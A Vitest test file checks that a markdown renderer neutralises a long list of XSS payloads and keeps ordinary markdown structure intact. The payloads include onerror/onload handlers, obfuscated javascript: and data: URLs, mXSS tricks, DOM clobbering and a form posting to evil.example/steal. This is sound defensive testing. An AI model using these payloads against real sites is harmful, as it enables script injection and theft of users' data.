// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { renderMarkdown, renderMarkdownSegments } from '@/lib/markdown';
import { assertInert, mountHtml, mountSegments } from '@/lib/markdown.testkit';

const PAYLOADS: Record<string, string> = {
    'img onerror, unquoted': '<img src=x onerror=alert(1)>',
    'img onerror, single-quoted': "<img src=x onerror='alert(1)'>",
    'svg/onload': '<svg/onload=alert(1)>',
    'markdown link to javascript:': '[x](javascript:alert(1))',
    'anchor href javascript:': '<a href="javascript:alert(1)">x</a>',
    'form action':
        '<form action="https://evil.example/steal"><input name="q"><button>go</button></form>',
    'math with xlink:href':
        '<math><maction actiontype="statusline" xlink:href="javascript:alert(1)">click</maction></math>',
    'details ontoggle':
        '<details open ontoggle=alert(1)><summary>x</summary></details>',
    'data: URL link':
        '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
    'data: URL image':
        '![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)',
    'base tag': '<base href="https://evil.example/">',
    'meta refresh':
        '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    'link stylesheet':
        '<link rel="stylesheet" href="https://evil.example/x.css">',
    'script tag': '<script>alert(1)</script>',
    'iframe srcdoc': '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    'markdown image javascript:': '![x](javascript:alert(1))',
    'entity-encoded scheme': '<a href="&#106;avascript:alert(1)">x</a>',
    'hex-entity scheme with colon entity':
        '<a href="&#x6A;avascript&#58;alert(1)">x</a>',
    'mixed-case scheme': '<a href="JaVaScRiPt:alert(1)">x</a>',
    'mixed-case markdown link': '[x](JaVaScRiPt:alert(1))',
    'tab-split scheme': '<a href="java\tscript:alert(1)">x</a>',
    'newline-split scheme': '<a href="java\nscript:alert(1)">x</a>',
    'entity tab-split scheme': '<a href="java&#x09;script:alert(1)">x</a>',
    'vbscript:': '<a href="vbscript:msgbox(1)">x</a>',
    'svg use xlink:href':
        '<svg><use xlink:href="data:image/svg+xml;base64,PHN2ZyBpZD0neCcgeG1sbnM9J2h0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnJz48aW1hZ2UgaHJlZj0nMScgb25lcnJvcj0nYWxlcnQoMSknLz48L3N2Zz4=#x"></use></svg>',
    'nested broken script': '<scr<script>ipt>alert(1)</scr</script>ipt>',
    'mXSS math/mtext/table/mglyph/style':
        '<math><mtext><table><mglyph><style><img src onerror=alert(1)>',
    'mXSS noscript':
        '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    'style attribute': '<p style="background:url(javascript:alert(1))">x</p>',
    'protocol-relative link': '<a href="//evil.example/">x</a>',
    'backslash protocol-relative link': '<a href="/\\evil.example/">x</a>',
    'issue-ref placeholder smuggled through an attribute':
        '<a title="<b>ENG-1</b><img src=x onerror=alert(1)>" href="https://ok.example">x</a>',
    'issue wrapper with markup':
        '<issue id="1"><img src=x onerror=alert(1)>ENG-1</issue>',
    'literal placeholder with markup':
        '<<ISSUE-REF:ENG-1>><img src=x onerror=alert(1)>',
    'table inside an attribute value':
        '<a title="<table></table>" href="https://ok.example">x</a><img src=x onerror=alert(1)>',
    'other schemes (ftp, file, tel, smb, ms-settings)':
        '<a href="ftp://e.example/">a</a><a href="file:///etc/passwd">b</a><a href="tel:+1">c</a><a href="smb://e.example/s">d</a><img src="ms-settings:display">',
    'double backslash host': '<a href="\\\\evil.example/">x</a>',
    'backslash-slash host': '<a href="\\/evil.example/">x</a>',
    'slash-tab-slash host': '<a href="/\t/evil.example/">x</a>',
    'leading control characters': '<a href="&#1;&#2;javascript:alert(1)">x</a>',
    'id and name (DOM clobbering)':
        '<a id="currentScript" name="x" href="https://ok.example">x</a><img name="body" src="https://ok.example/a.png">',
    'checkbox with src and formaction':
        '<input type="checkbox" src="javascript:alert(1)" formaction="javascript:alert(1)" name="q">',
    'reference inside a list item':
        '- [ ] fix ENG-1 <img src=x onerror=alert(1)> today',
    'reference inside a table cell':
        '| a | b |\n|---|---|\n| ENG-1 <img src=x onerror=alert(1)> | x |',
    'reference inside link text':
        '[see ENG-1 <img src=x onerror=alert(1)>](javascript:alert(1))',
};

describe('renderMarkdown output is inert', () => {
    for (const [name, payload] of Object.entries(PAYLOADS)) {
        it(name, () => assertInert(mountHtml(payload)));
    }
});

describe('MarkdownContent segments are inert', () => {
    for (const [name, payload] of Object.entries(PAYLOADS)) {
        it(name, () => assertInert(mountSegments(payload)));
    }
});

describe('code keeps markup as text', () => {
    it('shows an onerror payload in a code span as text', () => {
        const root = mountSegments('`<img src=x onerror=alert(1)>`');
        assertInert(root);
        expect(root.querySelector('code')?.textContent).toBe(
            '<img src=x onerror=alert(1)>',
        );
    });
});

describe('ordinary GFM keeps its visible structure', () => {
    const source = [
        '# Title',
        '',
        '## Sub',
        '',
        'Some **bold**, *em* and ~~gone~~ text with `code`.',
        '',
        '- one',
        '- two',
        '',
        '1. first',
        '2. second',
        '',
        '| A | B |',
        '|:--|--:|',
        '| 1 | 2 |',
        '',
        '```',
        'if (a < b && c > d) {}',
        '```',
        '',
        '> quoted',
        '',
        '---',
        '',
        '[docs](https://example.com/docs) and [rel](/issues/ENG-1) and <mailto:a@example.com>',
        '',
        '![logo](https://example.com/logo.png "Logo")',
    ].join('\n');

    it('renders headings, lists, table, code, quote, rule, links and image', () => {
        const root = mountSegments(source);
        assertInert(root);
        expect(root.querySelector('h1')?.textContent).toBe('Title');
        expect(root.querySelector('h2')?.textContent).toBe('Sub');
        expect(root.querySelector('strong')?.textContent).toBe('bold');
        expect(root.querySelector('em')?.textContent).toBe('em');
        expect(root.querySelector('del')?.textContent).toBe('gone');
        expect(root.querySelectorAll('ul > li')).toHaveLength(2);
        expect(root.querySelectorAll('ol > li')).toHaveLength(2);
        expect(
            root.querySelector('div.overflow-x-auto > table'),
        ).not.toBeNull();
        expect(
            Array.from(root.querySelectorAll('th')).map((t) => t.textContent),
        ).toEqual(['A', 'B']);
        expect(root.querySelector('th')?.getAttribute('align')).toBe('left');
        expect(root.querySelector('pre > code')?.textContent).toBe(
            'if (a < b && c > d) {}\n',
        );
        expect(root.querySelector('blockquote')?.textContent?.trim()).toBe(
            'quoted',
        );
        expect(root.querySelector('hr')).not.toBeNull();
        const hrefs = Array.from(root.querySelectorAll('a')).map((a) =>
            a.getAttribute('href'),
        );
        expect(hrefs).toEqual([
            'https://example.com/docs',
            '/issues/ENG-1',
            'mailto:a@example.com',
        ]);
        const img = root.querySelector('img');
        expect(img?.getAttribute('src')).toBe('https://example.com/logo.png');
        expect(img?.getAttribute('alt')).toBe('logo');
        expect(img?.getAttribute('title')).toBe('Logo');
    });

    it('turns an issue identifier into a ref segment, but not inside code', () => {
        const segs = renderMarkdownSegments('See ENG-12 and `ENG-13`.');
        expect(segs.filter((s) => s.kind === 'ref')).toEqual([
            { kind: 'ref', identifier: 'ENG-12' },
        ]);
        expect(
            mountSegments('See ENG-12 and `ENG-13`.').querySelector('code')
                ?.textContent,
        ).toBe('ENG-13');
    });

    it('unwraps the stored <issue id> wrapper into a ref segment', () => {
        const segs = renderMarkdownSegments(
            'Blocked by <issue id="0b7c">ENG-12</issue>.',
        );
        expect(segs.filter((s) => s.kind === 'ref')).toEqual([
            { kind: 'ref', identifier: 'ENG-12' },
        ]);
        expect(
            mountSegments(
                'Blocked by <issue id="0b7c">ENG-12</issue>.',
            ).textContent?.trim(),
        ).toBe('Blocked by ENG-12.');
    });

    it('leaves identifiers as plain text in renderMarkdown', () => {
        expect(mountHtml('See ENG-12.').textContent?.trim()).toBe(
            'See ENG-12.',
        );
    });

    it('gives links rel="noopener noreferrer" and no target', () => {
        const a = mountSegments('[docs](https://example.com)').querySelector(
            'a',
        );
        expect(a?.getAttribute('rel')).toBe('noopener noreferrer');
        expect(a?.hasAttribute('target')).toBe(false);
    });

    it('keeps only checkbox inputs', () => {
        const root = mountSegments(
            '<input type="text" value="x"> <input type="image" src="https://e.example/a.png"> <input>',
        );
        expect(root.querySelectorAll('input')).toHaveLength(0);
    });

    it('keeps the table wrapper class but no other class', () => {
        const root = mountSegments(
            '<div class="fixed inset-0 z-50">overlay</div>\n\n<p class="overflow-x-auto">p</p>',
        );
        expect(root.querySelectorAll('[class]')).toHaveLength(0);
    });

    it('keeps references in list items, table cells and link text as refs', () => {
        for (const source of [
            '- [ ] fix ENG-1 today',
            '| a |\n|---|\n| ENG-1 |',
            '[see ENG-1](https://example.com)',
        ]) {
            expect(
                renderMarkdownSegments(source).filter((s) => s.kind === 'ref'),
            ).toEqual([{ kind: 'ref', identifier: 'ENG-1' }]);
        }
    });

    it('keeps details/summary and raw-HTML start and align', () => {
        const root = mountSegments(
            '<details open><summary>More</summary>Body</details>\n\n<ol start="3"><li>c</li></ol>\n\n<table><tr><td align="right">r</td></tr></table>',
        );
        assertInert(root);
        expect(root.querySelector('details')?.hasAttribute('open')).toBe(true);
        expect(root.querySelector('summary')?.textContent).toBe('More');
        expect(root.querySelector('ol')?.getAttribute('start')).toBe('3');
        expect(root.querySelector('td')?.getAttribute('align')).toBe('right');
    });

    it('adds no target to raw-HTML links and drops a target the author wrote', () => {
        const root = mountSegments(
            '<a href="https://example.com" target="_top">x</a>',
        );
        expect(root.querySelector('a')?.hasAttribute('target')).toBe(false);
        expect(root.querySelector('a')?.getAttribute('rel')).toBe(
            'noopener noreferrer',
        );
    });

    it('fails closed to empty output for empty input', () => {
        expect(renderMarkdown('')).toBe('');
        expect(renderMarkdownSegments(null)).toEqual([]);
    });

    it('keeps task-list checkboxes clickable (no disabled attribute)', () => {
        const root = mountSegments('- [ ] todo\n- [x] done');
        const boxes = Array.from(
            root.querySelectorAll('input'),
        ) as HTMLInputElement[];
        expect(boxes.map((b) => [b.type, b.checked, b.disabled])).toEqual([
            ['checkbox', false, false],
            ['checkbox', true, false],
        ]);
    });
});
